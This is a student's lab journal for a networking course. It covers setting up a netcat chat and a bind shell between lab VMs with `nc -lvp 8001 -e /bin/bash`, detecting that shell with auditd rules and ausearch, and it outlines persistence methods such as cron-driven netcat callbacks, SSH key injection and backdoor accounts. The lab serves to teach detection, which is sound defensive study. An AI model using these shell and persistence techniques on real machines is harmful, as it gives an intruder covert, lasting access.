# Backdoor Lab: Netcat & APT Persistence

## NET 215-01 Tech Journal

## [February 16, 2026]

### Topics Covered

* Advanced Persistent Threat (APT) backdoor techniques
* Netcat for establishing remote shells
* Linux Auditing System (auditd) and audit rules
* Network persistence and exfiltration concepts
* System call monitoring (bind, connect, execve)
* Log analysis with ausearch

### Key Concepts

* **APT (Advanced Persistent Threat)**: A sophisticated attacker who gains and maintains long-term access to a target system
* **Backdoor**: A covert method of bypassing normal authentication to maintain access to a compromised system
* **Netcat (nc)**: A lightweight networking tool used to read/write data across network connections - often called the "Swiss Army knife" of networking
* **Reverse Shell**: A shell session initiated from the victim's machine back to the attacker
* **Bind Shell**: A shell that listens on a port on the victim's machine waiting for an attacker to connect
* **Persistence**: Techniques used by attackers to maintain access to a system even after reboots or credential changes
* **Exfiltration**: Unauthorized transfer of data from a compromised system
* **auditd**: Linux Auditing System daemon that logs system calls and security-relevant events
* **ausearch**: Command-line tool used to search and analyze auditd log files
* **execve**: Linux system call that executes a program (used to launch /bin/bash)

### Commands & Syntax

```
nc -lvp 8001
```

**What it does**: Starts a netcat listener (-l) on port 8001 in verbose mode (-v)

```
nc -lvp 8001 -e /bin/bash
```

**What it does**: Starts a listener and pipes bash shell input/output over the connection - giving the connecting party a remote shell on this machine

```
nc X.X.X.X 8001
```

**What it does**: Connects to a netcat listener at the specified IP address on port 8001

```
sudo apt install auditd audispd-plugins
```

**What it does**: Installs the Linux audit daemon and plugins

```
sudo systemctl enable auditd
sudo systemctl start auditd
sudo systemctl status auditd
```

**What it does**: Enables auditd to start on boot, starts the service, and checks its running status

```
sudo ausearch -m USER_LOGIN -ts recent
```

**What it does**: Searches audit logs for USER_LOGIN events from the last 10 minutes

```
sudo ausearch -k bash-from-nc -i | grep 8001
```

**What it does**: Searches audit logs for events tagged with the bash-from-nc key, converts output to human-readable format, and filters for port 8001

```
sudo ausearch -k socket-bind | grep 8001
```

**What it does**: Searches audit logs for bind syscall events and filters for port 8001

```
sudo ausearch -k socket-connect -i | grep 8001
```

**What it does**: Searches audit logs for connect syscall events and filters for port 8001

---

## Lab Work

### Lab Name: Backdoor Lab - Netcat & APT Persistence

### What we did:

**Part 1 & 2: Preparation and Installing auditd**
* Logged into Kali Linux VM
* Changed hostname to kali01-Drew
* Verified apt update worked (ran keyring fix if needed)
* Installed auditd and audispd-plugins
* Enabled and started auditd service
* Logged out and back in to generate login events
* Verified logs were being written with ausearch

**Part 3: Setting Up Audit Rules**
* Ran `which bash` to find bash path (/usr/bin/bash)
* Created persistent rules file: `/etc/audit/rules.d/netcat-lab.rules`
* Added three audit rules to the file:
  * Rule 1: Log all executions of /usr/bin/bash
  * Rule 2: Log all bind() system calls
  * Rule 3: Log all connect() system calls
* Restarted auditd to apply rules

**Part 4: IM on the DL (Netcat Chat)**
* Bob started listener: `nc -lvp 8001`
* Eve connected: `nc [Bob's IP] 8001`
* Eve typed message confirming connection
* Bob received message on screen
* Demonstrated raw TCP communication between two hosts

**Part 5: Remote Shell (nc -e /bin/bash)**
* Bob broke previous session (Ctrl+C)
* Bob restarted listener with bash: `nc -lvp 8001 -e /bin/bash`
* Eve connected to Bob's machine
* Eve ran `hostname` - saw Bob's computer name returned
* Eve ran `ifconfig` - saw Bob's IP address and network configuration
* Eve created and wrote to a file:
  * `touch FakeEvidenceHere.txt`
  * `echo "password is 1337" > FakeEvidenceHere.txt`
* Bob opened new terminal and ran `cat FakeEvidenceHere.txt` - confirmed file exists with content
* Switched roles and repeated entire process

**Part 6: Log Analysis**
* Ran ausearch for bash executions: `sudo ausearch -k bash-from-nc -i | grep 8001`
* Ran ausearch for bind events: `sudo ausearch -k socket-bind | grep 8001`
* Ran ausearch for connect events: `sudo ausearch -k socket-connect -i | grep 8001`
* Analyzed log output to see what auditd captured

### Audit Rules File Contents:

```
-a always,exit -F arch=b64 -S execve -F path=/usr/bin/bash -k bash-from-nc
-a always,exit -F arch=b64 -S bind -k socket-bind
-a always,exit -F arch=b64 -S connect -k socket-connect
```

---

## Results/observations:

**Netcat Chat (Part 3):**
* Successfully established plain TCP communication between two VMs
* No encryption - messages sent and received in plain text
* Demonstrates how easy it is to establish covert communication channels
* No authentication required to connect

**Remote Shell (Part 4):**
* `nc -lvp 8001 -e /bin/bash` gave Eve full command-line access to Bob's machine
* Eve could run any command as if sitting at Bob's keyboard
* `hostname` returned Bob's machine name - confirming Eve was on Bob's system
* `ifconfig` returned Bob's network configuration - not Eve's
* FakeEvidenceHere.txt was created and stored on **Bob's** filesystem
* Bob could see and read the file from his own machine

**Log Analysis Results:**
* auditd successfully captured bash executions tied to port 8001
* Bind rule logged when Bob's machine opened the listening port
* Connect rule logged when Eve's machine connected
* Logs captured timestamp, user, process ID, parent process, and command

---

## Reflection Questions

**Q1: How did nc -lvp 8001 and nc X.X.X.X 8001 produce an interactive shell? Which side executes the shell?**

When Bob runs `nc -lvp 8001`, netcat opens a TCP listener on port 8001. When Eve connects with `nc X.X.X.X 8001`, a raw TCP tunnel is established between the two machines. In the plain chat version (Part 3), neither side executes a shell - it's just a raw data pipe. However in Part 4 when Bob adds `-e /bin/bash`, **Bob's machine** is the one executing the shell process. The `-e` flag tells netcat to pipe the stdin/stdout of /bin/bash over the network connection. So Eve's keystrokes are sent to Bob's bash, and bash's output is sent back to Eve's terminal - giving Eve full interactive control over a shell running on Bob's system.

**Q2: What is the difference between nc -lvp 8001 and nc -lvp 8001 -e /bin/bash? Why does -e change the attacker's capabilities?**

Without `-e`, netcat is just a data pipe - anything typed on one end appears on the other end as plain text, like a simple chat. With `-e /bin/bash`, netcat spawns a bash shell and connects its input/output to the network socket. This fundamentally changes the attacker's capabilities because Eve is no longer just exchanging text - she is executing real commands on Bob's system. She can read files, create files, check network configurations, install software, and potentially escalate privileges. The `-e` flag is what transforms a simple connection into a fully functional remote shell.

**Q3: Why does sending plain text demonstrate persistence of command execution, and where is the file stored?**

When Eve runs `echo "password is 1337" > FakeEvidenceHere.txt`, she is executing a real command on Bob's machine through the shell. The file is written to Bob's filesystem - specifically in whatever directory the shell was launched from (typically Bob's home directory). This demonstrates persistence of command execution because the file stays on the system even after the netcat session ends. The data was exfiltrated or planted and now exists independently of the connection. An attacker could use this same technique to drop malware, create new user accounts, or modify system files that outlast the original session.

**Q4: How might an attacker escalate from this simple shell to long-term control?**

* **Persistence via cron jobs**: The attacker could add a cron job (`crontab -e`) that re-establishes a netcat connection every few minutes, ensuring access even after reboots or session drops
* **Privilege escalation**: The attacker could search for SUID binaries (`find / -perm -4000`), exploit sudo misconfigurations, or use kernel exploits to gain root access
* **SSH key injection**: With shell access, the attacker could add their own public SSH key to `~/.ssh/authorized_keys`, giving them permanent passwordless SSH access
* **Installing a rootkit**: With root access, the attacker could install a rootkit that hides processes, files, and network connections from the system administrator
* **Creating a backdoor user**: The attacker could add a new user account (`useradd`) with sudo privileges that survives password changes on the original account

**Q5: What specific information does the audit log capture? Identify 4 key fields.**

* **Timestamp (time field)**: Records exactly when the bash execution occurred - invaluable for timeline reconstruction and correlating with other events on the network
* **UID/User**: Records which user account executed bash - helps identify if a legitimate user or a compromised account triggered the event
* **PID (Process ID)**: The unique process ID of the bash instance - allows analysts to correlate this event with other system calls made by the same process
* **PPID (Parent Process ID)**: The ID of the process that spawned bash - this is critical because in a netcat attack the parent process would be nc rather than a normal shell or login process, which immediately flags suspicious behavior
* **Command/exe path**: The full path of the executed binary - confirms the exact binary that was run and can detect if a fake "bash" binary was used instead of the legitimate one

**Q6: Would your current rules detect netcat on port 443? How could you make rules more flexible?**

Yes - the current audit rules **would still detect** the activity even if port 443 was used, because the rules are based on system calls (execve, bind, connect) rather than specific port numbers. The `grep 8001` in the ausearch command is just filtering the output for display - the events are still logged regardless of port. However if the attacker renamed their shell binary to something other than `/usr/bin/bash` (e.g. used `/usr/bin/sh` or a custom binary), the bash-from-nc rule would miss it. To make rules more flexible you could:
* Add additional rules for other shell binaries (`/bin/sh`, `/usr/bin/zsh`, `/usr/bin/python3`)
* Remove the port-specific grep filter and review all bind/connect events
* Add rules monitoring specific directories for new file creation
* Use `-F path` to monitor the entire `/bin` and `/usr/bin` directories for executions

---

## Notes & Questions

* Netcat is a powerful dual-use tool - legitimate for testing, dangerous in the wrong hands
* The `-e` flag is often disabled in modern "safe" versions of netcat (ncat) for security reasons
* Always run auditd on production systems to maintain security visibility
* Audit rules created with auditctl are not persistent - always save rules to `/etc/audit/rules.d/`
* Port 443 (HTTPS) is commonly used by attackers to blend in with normal web traffic
* Understanding attacker techniques is essential for building effective defenses
* The cat command stands for concatenate - it reads and outputs file contents
* Netcat derives its name from the cat command since it "cats" data across networks